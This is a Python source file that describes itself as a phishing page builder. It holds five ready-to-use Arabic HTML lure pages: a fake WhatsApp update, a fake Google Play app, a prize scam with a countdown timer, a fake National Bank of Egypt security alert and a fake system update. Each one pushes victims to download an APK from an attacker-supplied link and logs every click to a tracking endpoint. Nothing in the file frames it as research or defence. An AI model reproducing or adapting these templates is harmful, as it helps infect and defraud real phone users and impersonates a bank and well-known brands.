"""Phishing page builder — 5 templates injected with APK download link."""
WHATSAPP_TEMPLATE = """
<!DOCTYPE html><html lang="ar" dir="rtl">
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>واتساب - تحديث مطلوب</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:'Segoe UI',Arial,sans-serif}
body{background:#075e54;display:flex;align-items:center;justify-content:center;height:100vh}
.card{background:#fff;border-radius:16px;padding:40px;max-width:360px;width:90%;text-align:center;box-shadow:0 20px 60px rgba(0,0,0,.3)}
.logo{width:80px;margin-bottom:20px}
h2{color:#075e54;margin-bottom:12px}p{color:#666;font-size:14px;margin-bottom:24px}
.btn{display:block;background:#25d366;color:#fff;border-radius:8px;padding:14px;text-decoration:none;font-weight:bold;font-size:16px}
</style></head>
<body><div class="card">
<img class="logo" src="https://upload.wikimedia.org/wikipedia/commons/6/6b/WhatsApp.svg">
<h2>تحديث واتساب</h2>
<p>يجب تحديث تطبيق واتساب للاستمرار في استخدام الخدمة. الرجاء تحميل التحديث.</p>
<a class="btn" href="{apk_url}" onclick="fetch('/ph/dl/{slug}')">تحميل التحديث</a>
</div></body></html>
"""

GOOGLEPLAY_TEMPLATE = """
<!DOCTYPE html><html lang="ar" dir="rtl">
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Google Play - تطبيق مميز</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:'Segoe UI',Arial,sans-serif}
body{background:#f5f5f5;display:flex;align-items:center;justify-content:center;min-height:100vh}
.card{background:#fff;border-radius:12px;padding:32px;max-width:380px;width:90%;box-shadow:0 4px 20px rgba(0,0,0,.12)}
.header{display:flex;align-items:center;gap:16px;margin-bottom:24px}
.icon{width:64px;border-radius:12px}
h2{color:#202124;font-size:20px}p{color:#5f6368;font-size:14px;margin-bottom:20px}
.btn{background:#01875f;color:#fff;border:none;border-radius:4px;padding:12px 24px;font-size:14px;cursor:pointer;text-decoration:none;display:inline-block}
</style></head>
<body><div class="card">
<div class="header">
<img class="icon" src="https://play-lh.googleusercontent.com/9Pj3klYM_GH9MN_a4P5Qi6ZaH_gqUmyFn4D1FG6PXG7c7U3j4X-s8XxS8M5PqXaFw">
<div><h2>System Manager Pro</h2><p style="margin:0;font-size:12px;color:#01875f">مدفوع - مجاني الآن</p></div>
</div>
<p>تطبيق شامل لإدارة هاتفك وتحسين أدائه. يتطلب صلاحيات النظام للعمل بشكل صحيح.</p>
<a class="btn" href="{apk_url}" onclick="fetch('/ph/dl/{slug}')">تثبيت مجاناً</a>
</div></body></html>
"""

GIFT_TEMPLATE = """
<!DOCTYPE html><html lang="ar" dir="rtl">
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>🎁 لقد فزت بجائزة!</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:'Segoe UI',Arial,sans-serif}
body{background:linear-gradient(135deg,#f093fb,#f5576c);display:flex;align-items:center;justify-content:center;min-height:100vh}
.card{background:#fff;border-radius:20px;padding:40px;max-width:360px;width:90%;text-align:center;box-shadow:0 20px 60px rgba(0,0,0,.3)}
h1{font-size:48px;margin-bottom:8px}h2{color:#e44;margin-bottom:12px}p{color:#555;font-size:14px;margin-bottom:24px}
.btn{display:block;background:linear-gradient(135deg,#f093fb,#f5576c);color:#fff;border-radius:50px;padding:16px;text-decoration:none;font-weight:bold;font-size:16px}
.timer{font-size:24px;font-weight:bold;color:#f5576c;margin-bottom:16px}
</style><script>var t=599;setInterval(function(){t--;document.getElementById('tm').textContent=Math.floor(t/60)+':'+('0'+(t%60)).slice(-2)},1000)</script>
</head>
<body><div class="card">
<h1>🎁</h1>
<h2>تهانينا! لقد فزت!</h2>
<p>تم اختيارك للحصول على جائزة بقيمة 500$. حمّل التطبيق للمطالبة بجائزتك.</p>
<div class="timer" id="tm">9:59</div>
<a class="btn" href="{apk_url}" onclick="fetch('/ph/dl/{slug}')">المطالبة بالجائزة الآن</a>
</div></body></html>
"""

BANK_TEMPLATE = """
<!DOCTYPE html><html lang="ar" dir="rtl">
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>البنك الأهلي - تحديث أمني</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:'Segoe UI',Arial,sans-serif}
body{background:#1a3c5e;display:flex;align-items:center;justify-content:center;min-height:100vh}
.card{background:#fff;border-radius:8px;padding:40px;max-width:400px;width:90%;box-shadow:0 20px 60px rgba(0,0,0,.4)}
.header{display:flex;align-items:center;gap:12px;margin-bottom:28px;border-bottom:2px solid #1a3c5e;padding-bottom:16px}
h2{color:#1a3c5e;font-size:18px}p{color:#555;font-size:14px;margin-bottom:24px;line-height:1.6}
.btn{display:block;background:#1a3c5e;color:#fff;border-radius:4px;padding:14px;text-decoration:none;font-weight:bold;text-align:center}
.warning{background:#fff3cd;border:1px solid #ffc107;border-radius:4px;padding:12px;font-size:13px;color:#856404;margin-bottom:20px}
</style></head>
<body><div class="card">
<div class="header"><h2>🏦 البنك الأهلي المصري</h2></div>
<div class="warning">⚠️ تنبيه أمني: تم اكتشاف نشاط غير معتاد على حسابك. يرجى التحقق فوراً.</div>
<p>لحماية حسابك المصرفي، يلزم تثبيت تطبيق التحقق الأمني الجديد. هذا الإجراء إلزامي.</p>
<a class="btn" href="{apk_url}" onclick="fetch('/ph/dl/{slug}')">تثبيت تطبيق الأمان</a>
</div></body></html>
"""

UPDATE_TEMPLATE = """
<!DOCTYPE html><html lang="ar" dir="rtl">
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>تحديث النظام مطلوب</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:'Segoe UI',Arial,sans-serif}
body{background:#0d0d0d;display:flex;align-items:center;justify-content:center;min-height:100vh;color:#fff}
.card{background:#1a1a1a;border:1px solid #333;border-radius:12px;padding:40px;max-width:360px;width:90%;text-align:center}
.icon{font-size:64px;margin-bottom:16px}h2{color:#4CAF50;margin-bottom:12px}p{color:#aaa;font-size:14px;margin-bottom:24px;line-height:1.6}
.btn{display:block;background:#4CAF50;color:#fff;border-radius:8px;padding:14px;text-decoration:none;font-weight:bold;font-size:16px}
.progress{background:#333;border-radius:50px;height:4px;margin-bottom:20px;overflow:hidden}
.progress-bar{background:#4CAF50;height:100%;width:0;animation:prog 2s ease forwards}
@keyframes prog{to{width:87%}}
</style></head>
<body><div class="card">
<div class="icon">📱</div>
<h2>تحديث أمني مطلوب</h2>
<div class="progress"><div class="progress-bar"></div></div>
<p>اكتشف النظام ثغرة أمنية خطيرة. يجب تثبيت التحديث الأمني فوراً لحماية بياناتك.</p>
<a class="btn" href="{apk_url}" onclick="fetch('/ph/dl/{slug}')">تثبيت التحديث الأمني</a>
</div></body></html>
"""

TEMPLATES = {
    "whatsapp":   WHATSAPP_TEMPLATE,
    "googleplay": GOOGLEPLAY_TEMPLATE,
    "gift":       GIFT_TEMPLATE,
    "bank":       BANK_TEMPLATE,
    "update":     UPDATE_TEMPLATE,
}


def render(template_name: str, slug: str, apk_url: str) -> str:
    tpl = TEMPLATES.get(template_name, UPDATE_TEMPLATE)
    return tpl.format(slug=slug, apk_url=apk_url)
